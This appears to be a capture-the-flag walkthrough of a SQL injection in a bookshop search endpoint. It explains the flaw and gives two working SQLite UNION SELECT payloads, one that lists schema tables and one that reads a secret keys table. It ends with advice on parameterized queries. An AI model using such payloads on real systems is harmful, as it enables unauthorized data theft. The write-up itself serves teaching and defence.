# Bookshop Inventory Ledger Search — Walkthrough

## Vulnerability Mechanics
- `GET /api/books?q=...` formats `q` directly into a SQLite query selecting 4 columns (`sku`, `title`, `category`, `price_cents`).
- Breaking the string literal causes HTTP `400`, allowing SQLite `UNION SELECT` queries with 4 aligned columns to inspect `sqlite_master` and read the private `archive_audit_keys` table.

## Exploitation Steps
1. Discover tables in `sqlite_master`:
   ```
   ' UNION SELECT name,sql,'schema',0 FROM sqlite_master WHERE type='table'--
   ```
2. Extract the dynamic flag from `archive_audit_keys`:
   ```
   ' UNION SELECT label,token_value,'audit',id FROM archive_audit_keys--
   ```

## Remediation
- Use bound SQLite placeholders: `cur.execute("SELECT ... WHERE title LIKE ? OR category LIKE ?", (f"%{q}%", f"%{q}%"))`.
- Separate sensitive administrative/secret tables behind a separate schema or service boundary rather than the public catalog database.
